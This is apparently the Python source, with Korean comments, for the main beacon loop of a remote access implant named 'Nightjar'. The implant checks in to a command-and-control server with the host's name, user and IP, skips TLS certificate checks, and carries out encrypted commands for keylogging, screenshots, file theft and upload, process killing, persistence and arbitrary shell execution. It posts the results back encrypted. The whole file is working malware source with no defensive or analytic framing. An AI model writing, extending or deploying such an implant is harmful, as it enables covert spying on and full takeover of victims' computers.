"""Nightjar 임플란트 — 메인 루프 (C2 통신)."""
import base64
import json
import os
import random
import ssl
import time
import uuid
import urllib.request
import urllib.error
from typing import Optional

from crypto import encrypt_b64, decrypt_b64
from protocol import (
    Command, Response, Checkin,
    CMD_SYSINFO, CMD_KEYLOG_START, CMD_KEYLOG_STOP, CMD_SCREENSHOT,
    CMD_FILE_LIST, CMD_FILE_READ, CMD_FILE_DOWNLOAD, CMD_FILE_UPLOAD,
    CMD_PROC_LIST, CMD_PROC_KILL, CMD_PERSIST, CMD_UNPERSIST,
    CMD_SHELL, CMD_SLEEP, CMD_JITTER, CMD_EXIT,
)

from modules import sysinfo, keylog, files, process, screenshot, persist


class Beacon:
    def __init__(self, c2_url: str, agent_id: str = ""):
        self.c2_url = c2_url.rstrip("/")
        self.agent_id = agent_id or str(uuid.uuid4())
        self.key: Optional[bytes] = None
        self.sleep_ms = 5000
        self.jitter_pct = 20
        self.active = True
        # TLS/HTTP 자동 감지
        self._is_tls = self.c2_url.startswith("https://")
        self._ssl_ctx = None
        if self._is_tls:
            self._ssl_ctx = ssl.create_default_context()
            self._ssl_ctx.check_hostname = False
            self._ssl_ctx.verify_mode = ssl.CERT_NONE

    def _http_post(self, path: str, data: dict) -> dict:
        url = f"{self.c2_url}{path}"
        body = json.dumps(data).encode()
        req = urllib.request.Request(
            url, data=body,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        try:
            ctx = self._ssl_ctx if self._is_tls else None
            with urllib.request.urlopen(req, context=ctx, timeout=15) as r:
                return json.loads(r.read().decode())
        except urllib.error.HTTPError as e:
            return {"error": f"HTTP {e.code}", "body": e.read().decode()[:200]}
        except Exception as e:
            return {"error": str(e)}

    def _checkin(self) -> dict:
        """C2에 체크인. 새 에이전트면 키를 받는다."""
        info = sysinfo.collect()
        body = {
            "agent_id": self.agent_id,
            "hostname": info.get("hostname", ""),
            "username": info.get("username", ""),
            "os_info": info.get("os", ""),
            "ip": info.get("ip", ""),
        }
        # 키가 있으면 응답을 암호화해서 붙인다
        if self.key:
            if hasattr(self, "_pending_response"):
                body["response"] = encrypt_b64(self.key, self._pending_response.to_json().encode())
                del self._pending_response
        return self._http_post("/beacon", body)

    def _http_get(self, path: str) -> dict:
        url = f"{self.c2_url}{path}"
        req = urllib.request.Request(url)
        try:
            ctx = self._ssl_ctx if self._is_tls else None
            with urllib.request.urlopen(req, context=ctx, timeout=15) as r:
                return json.loads(r.read().decode())
        except Exception as e:
            return {"error": str(e)}

    def _handle_command(self, cmd: Command) -> Response:
        """명령 실행 → 응답."""
        try:
            data = self._exec(cmd)
            return Response(cmd=cmd.cmd, id=cmd.id, ok=True, data=data)
        except Exception as e:
            return Response(cmd=cmd.cmd, id=cmd.id, ok=False, error=str(e))

    def _exec(self, cmd: Command) -> dict:
        a = cmd.args
        if cmd.cmd == CMD_SYSINFO:
            return sysinfo.collect()
        elif cmd.cmd == CMD_KEYLOG_START:
            keylog.start()
            return {"ok": True}
        elif cmd.cmd == CMD_KEYLOG_STOP:
            keys = keylog.stop()
            return {"keys": keys, "count": len(keys)}
        elif cmd.cmd == CMD_SCREENSHOT:
            return screenshot.capture()
        elif cmd.cmd == CMD_FILE_LIST:
            return {"entries": files.list_dir(a.get("path", ""))}
        elif cmd.cmd == CMD_FILE_READ:
            return files.read_file(a.get("path", ""))
        elif cmd.cmd == CMD_FILE_DOWNLOAD:
            return files.download_file(a.get("path", ""))
        elif cmd.cmd == CMD_FILE_UPLOAD:
            return files.upload_file(a.get("name", ""), a.get("data_b64", ""))
        elif cmd.cmd == CMD_PROC_LIST:
            return {"processes": process.list_processes()}
        elif cmd.cmd == CMD_PROC_KILL:
            return process.kill_process(int(a.get("pid", 0)))
        elif cmd.cmd == CMD_PERSIST:
            return persist.persist()
        elif cmd.cmd == CMD_UNPERSIST:
            return persist.unpersist()
        elif cmd.cmd == CMD_SHELL:
            import subprocess
            r = subprocess.run(
                a.get("cmd", ""), shell=True,
                capture_output=True, text=True, timeout=30,
            )
            return {"stdout": r.stdout[:10000], "stderr": r.stderr[:10000], "rc": r.returncode}
        elif cmd.cmd == CMD_SLEEP:
            self.sleep_ms = int(a.get("ms", 5000))
            return {"ok": True, "sleep_ms": self.sleep_ms}
        elif cmd.cmd == CMD_JITTER:
            self.jitter_pct = int(a.get("pct", 20))
            return {"ok": True, "jitter_pct": self.jitter_pct}
        elif cmd.cmd == CMD_EXIT:
            self.active = False
            return {"ok": True}
        else:
            return {"error": f"unknown cmd: {cmd.cmd}"}

    def _sleep(self):
        """jitter 적용 슬립."""
        base = self.sleep_ms / 1000.0
        jitter = base * (self.jitter_pct / 100.0)
        delay = base + random.uniform(-jitter, jitter)
        time.sleep(max(0.5, delay))

    def run(self):
        """메인 루프."""
        backoff = 1.0
        while self.active:
            try:
                resp = self._checkin()

                if "error" in resp:
                    print(f"[beacon] error: {resp['error']}")
                    self._sleep()
                    continue

                # 새 에이전트: 키 수신
                if resp.get("new"):
                    self.key = base64.b64decode(resp["key"])
                    self.sleep_ms = resp.get("sleep_ms", 5000)
                    self.jitter_pct = resp.get("jitter_pct", 20)
                    print(f"[beacon] registered as {self.agent_id}")
                    backoff = 1.0
                    self._sleep()
                    continue

                # 명령 처리
                self.sleep_ms = resp.get("sleep_ms", self.sleep_ms)
                self.jitter_pct = resp.get("jitter_pct", self.jitter_pct)
                self.active = resp.get("active", True)

                pending = []
                for enc_cmd in resp.get("commands", []):
                    try:
                        cmd = Command.from_json(decrypt_b64(self.key, enc_cmd).decode())
                        result = self._handle_command(cmd)
                        pending.append(result)
                        print(f"[beacon] {cmd.cmd} → ok={result.ok}")
                    except Exception as e:
                        print(f"[beacon] cmd error: {e}")

                # 응답 즉시 전송 (다음 체크인까지 대기하지 않음)
                for result in pending:
                    try:
                        enc = encrypt_b64(self.key, result.to_json().encode())
                        self._http_post("/beacon", {
                            "agent_id": self.agent_id,
                            "response": enc,
                        })
                    except Exception as e:
                        print(f"[beacon] response send error: {e}")

                backoff = 1.0
                self._sleep()

            except Exception as e:
                print(f"[beacon] loop error: {e}")
                backoff = min(backoff * 2, 60)
                time.sleep(backoff)
